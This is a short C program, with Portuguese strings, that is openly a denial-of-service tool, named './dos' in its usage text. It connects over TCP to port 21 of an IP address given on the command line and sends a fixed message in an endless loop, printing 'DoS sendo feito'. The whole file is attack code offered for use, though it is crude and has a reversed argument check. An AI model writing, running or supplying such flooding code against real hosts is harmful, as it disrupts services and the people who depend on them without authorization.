#include <stdio.h>
#include <netdb.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <unistd.h>
#include <stdio.h> 
#include <string.h>

int main(int argc, char *argv[]){


        if(argc>2){
                printf("Modo de uso --->  ./dos 192.19.19.111");
                return 0;
        }


        int meusocket;  
        char *destino = argv[1];
        struct sockaddr_in alvo;
        char* mensagem = "Dados do pacote\n";
        int  conecta;

        meusocket = socket(AF_INET, SOCK_STREAM,0);
        alvo.sin_family = AF_INET;
        alvo.sin_port = htons(21);
        alvo.sin_addr.s_addr = inet_addr(destino);      

        conecta = connect(meusocket,(struct sockaddr *)&alvo, sizeof alvo);

         while (send(meusocket, mensagem, strlen(mensagem), 0) != -1) {
                printf("Pacote enviado com sucesso!\n");
         }

         if (conecta == 0){
                printf("DoS  sendo feito -" );
        } else {
                printf("Conexão não aceita ou não feita");
        }



}
